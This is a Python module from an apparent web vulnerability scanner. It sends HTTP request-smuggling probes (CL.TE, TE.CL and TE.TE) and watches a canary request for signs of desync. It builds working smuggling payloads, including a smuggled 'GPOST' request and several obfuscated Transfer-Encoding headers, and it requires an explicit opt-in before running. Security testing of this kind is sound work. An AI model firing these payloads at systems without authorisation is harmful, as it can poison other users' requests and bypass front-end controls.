"""HTTP request-smuggling probes (CL.TE / TE.CL / TE.TE).

Sends intentionally ambiguous raw HTTP/1.1 bytes via
:mod:`siorf.utils.raw_http_client` and looks for front-end/back-end desync
signals on a keep-alive canary request.

Safety: all probes require explicit opt-in via ``config["invasive"] = True``.
"""

from __future__ import annotations

from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse

from siorf.utils.logger import Logger
from siorf.utils.raw_http_client import RawHttpResponse, send_keepalive_pair

logger = Logger.get_logger(__name__)

_CANARY_MARKER = "siorf-smuggle-canary"


class SmugglingEngine:
    """Classic PortSwigger-style request-smuggling differential probes."""

    def __init__(self, config: Optional[Dict[str, Any]] = None):
        self.config = config or {}
        self.logger = logger
        self.timeout = float(self.config.get("timeout", 10))
        # Minimum probes by default (single probe + canary per technique).
        self.probe_depth = max(1, int(self.config.get("probe_depth", 1)))

    def run(self, target_url: str) -> Dict[str, Any]:
        """Run enabled smuggling probes against ``target_url``.

        Returns an evidence dict. Requires ``invasive=True`` in config.
        """
        if not self.config.get("invasive"):
            return {
                "skipped": True,
                "reason": "invasive_opt_in_required",
                "probes": [],
                "findings": [],
            }

        host, port, path, tls = self._parse_target(target_url)
        techniques = self._techniques_to_run()
        probes: List[Dict[str, Any]] = []
        findings: List[Dict[str, Any]] = []

        for technique in techniques:
            for variant_idx in range(self.probe_depth):
                evidence = self._run_technique(technique, host, port, path, tls, variant_idx)
                probes.append(evidence)
                if evidence.get("desync_detected"):
                    findings.append(evidence)

        return {
            "skipped": False,
            "target": target_url,
            "host": host,
            "port": port,
            "tls": tls,
            "raw_socket_supported": True,
            "probes": probes,
            "findings": findings,
        }

    def _techniques_to_run(self) -> List[str]:
        requested = self.config.get("techniques")
        default = ["CL.TE", "TE.CL", "TE.TE"]
        if not requested:
            return default
        if isinstance(requested, str):
            return [requested]
        return [str(t) for t in requested]

    def _parse_target(self, target_url: str) -> Tuple[str, int, str, bool]:
        parsed = urlparse(target_url if "://" in target_url else f"http://{target_url}")
        host = parsed.hostname
        if not host:
            # Never silently fall back to loopback (or any host): a probe with
            # no resolvable target is a configuration error, not a reason to
            # attack 127.0.0.1.
            raise ValueError(f"smuggling target has no host: {target_url!r}")
        tls = (parsed.scheme or "http").lower() == "https"
        port = parsed.port or (443 if tls else 80)
        path = parsed.path or "/"
        if parsed.query:
            path = f"{path}?{parsed.query}"
        return host, port, path, tls

    def _run_technique(
        self,
        technique: str,
        host: str,
        port: int,
        path: str,
        tls: bool,
        variant_idx: int,
    ) -> Dict[str, Any]:
        probe_bytes, canary_bytes, meta = self._build_probe(technique, host, path, variant_idx)
        try:
            first, second = send_keepalive_pair(
                host,
                port,
                probe_bytes,
                canary_bytes,
                tls=tls,
                timeout=self.timeout,
            )
        except Exception as exc:  # noqa: BLE001
            self.logger.debug("smuggling probe %s failed: %s", technique, exc)
            return {
                "technique": technique,
                "variant": variant_idx,
                "desync_detected": False,
                "error": str(exc),
                **meta,
            }

        desync, signals = self._analyze_desync(first, second, technique)
        return {
            "technique": technique,
            "variant": variant_idx,
            "desync_detected": desync,
            "signals": signals,
            "probe_status_line": first.status_line,
            "canary_status_line": second.status_line,
            "probe_elapsed": first.elapsed,
            "canary_elapsed": second.elapsed,
            "canary_body_sample": (second.body or b"")[:500].decode("latin-1", errors="replace"),
            "request_bytes_sample": probe_bytes[:400].decode("latin-1", errors="replace"),
            **meta,
        }

    def _build_probe(
        self,
        technique: str,
        host: str,
        path: str,
        variant_idx: int,
    ) -> Tuple[bytes, bytes, Dict[str, Any]]:
        canary = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Connection: close\r\n"
            f"X-SIORF-Canary: {_CANARY_MARKER}\r\n"
            f"\r\n"
        ).encode("latin-1")

        if technique == "CL.TE":
            # Frontend honors CL; backend honors TE. Prefix after chunk terminator
            # becomes the start of a smuggled request for the next connection read.
            body = b"0\r\n\r\nG"
            headers = (
                f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                f"Transfer-Encoding: chunked\r\n"
                f"Connection: keep-alive\r\n"
                f"\r\n"
            ).encode("latin-1")
            return headers + body, canary, {"obfuscation": None}

        if technique == "TE.CL":
            # Frontend honors TE; backend honors CL. Declared CL is shorter than
            # the chunked payload so leftover bytes poison the next request.
            smuggled = (
                f"GPOST / HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Length: 15\r\n"
                f"\r\n"
                f"x=1"
            )
            chunk_size = format(len(smuggled), "x")
            body = f"{chunk_size}\r\n{smuggled}\r\n0\r\n\r\n".encode("latin-1")
            # CL points only at the first few bytes of the chunk framing.
            content_length = 4
            headers = (
                f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {content_length}\r\n"
                f"Transfer-Encoding: chunked\r\n"
                f"Connection: keep-alive\r\n"
                f"\r\n"
            ).encode("latin-1")
            return headers + body, canary, {"obfuscation": None}

        # TE.TE — obfuscated Transfer-Encoding so front/back disagree on which wins.
        obfuscations = [
            ("space_before_name", b" Transfer-Encoding: chunked"),
            ("tab_before_value", b"Transfer-Encoding:\tchunked"),
            ("duplicate_x", b"Transfer-Encoding: chunked\r\nTransfer-Encoding: x"),
            ("cow_obfuscation", b"Transfer-Encoding: cow\r\nTransfer-Encoding: chunked"),
        ]
        name, te_line = obfuscations[variant_idx % len(obfuscations)]
        body = b"0\r\n\r\n"
        headers = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"Connection: keep-alive\r\n"
        ).encode("latin-1") + te_line + b"\r\n\r\n"
        return headers + body, canary, {"obfuscation": name}

    def _analyze_desync(
        self,
        first: RawHttpResponse,
        second: RawHttpResponse,
        technique: str,
    ) -> Tuple[bool, List[str]]:
        signals: List[str] = []

        # Classic tell: canary hangs until timeout (socket drained incorrectly).
        if not second.status_line and second.elapsed >= (self.timeout * 0.8):
            signals.append("canary_timeout")

        # Canary got an unexpected status relative to a normal GET.
        if second.status_line and not second.status_line.startswith("HTTP/1."):
            signals.append("canary_malformed_status")

        status_code = self._status_code(second.status_line)
        if status_code in {400, 500} and technique in {"CL.TE", "TE.CL", "TE.TE"}:
            # Ambiguous alone, but useful with other signals.
            signals.append(f"canary_error_status_{status_code}")

        body_text = (second.body or b"").decode("latin-1", errors="replace").lower()
        if "gpost" in body_text or "smuggle" in body_text:
            signals.append("canary_reflected_smuggled_prefix")

        # Two status lines mashed into one read (desync leftover).
        if second.raw.count(b"HTTP/1.") > 1:
            signals.append("multiple_status_lines_in_canary")

        # Strong signals only → confirmed; weak solo error status is not enough.
        strong = {
            "canary_timeout",
            "canary_malformed_status",
            "canary_reflected_smuggled_prefix",
            "multiple_status_lines_in_canary",
        }
        desync = bool(strong.intersection(signals))
        if not desync and "canary_error_status_400" in signals and first.status_line:
            # CL/TE disagreement often yields 400 on the follow-up alone — treat as
            # suggestive only when probe itself got a normal-ish first response.
            if self._status_code(first.status_line) in {200, 204, 301, 302, 404}:
                signals.append("suggestive_cl_te_conflict")
        return desync, signals

    @staticmethod
    def _status_code(status_line: str) -> Optional[int]:
        parts = (status_line or "").split()
        if len(parts) >= 2 and parts[1].isdigit():
            return int(parts[1])
        return None
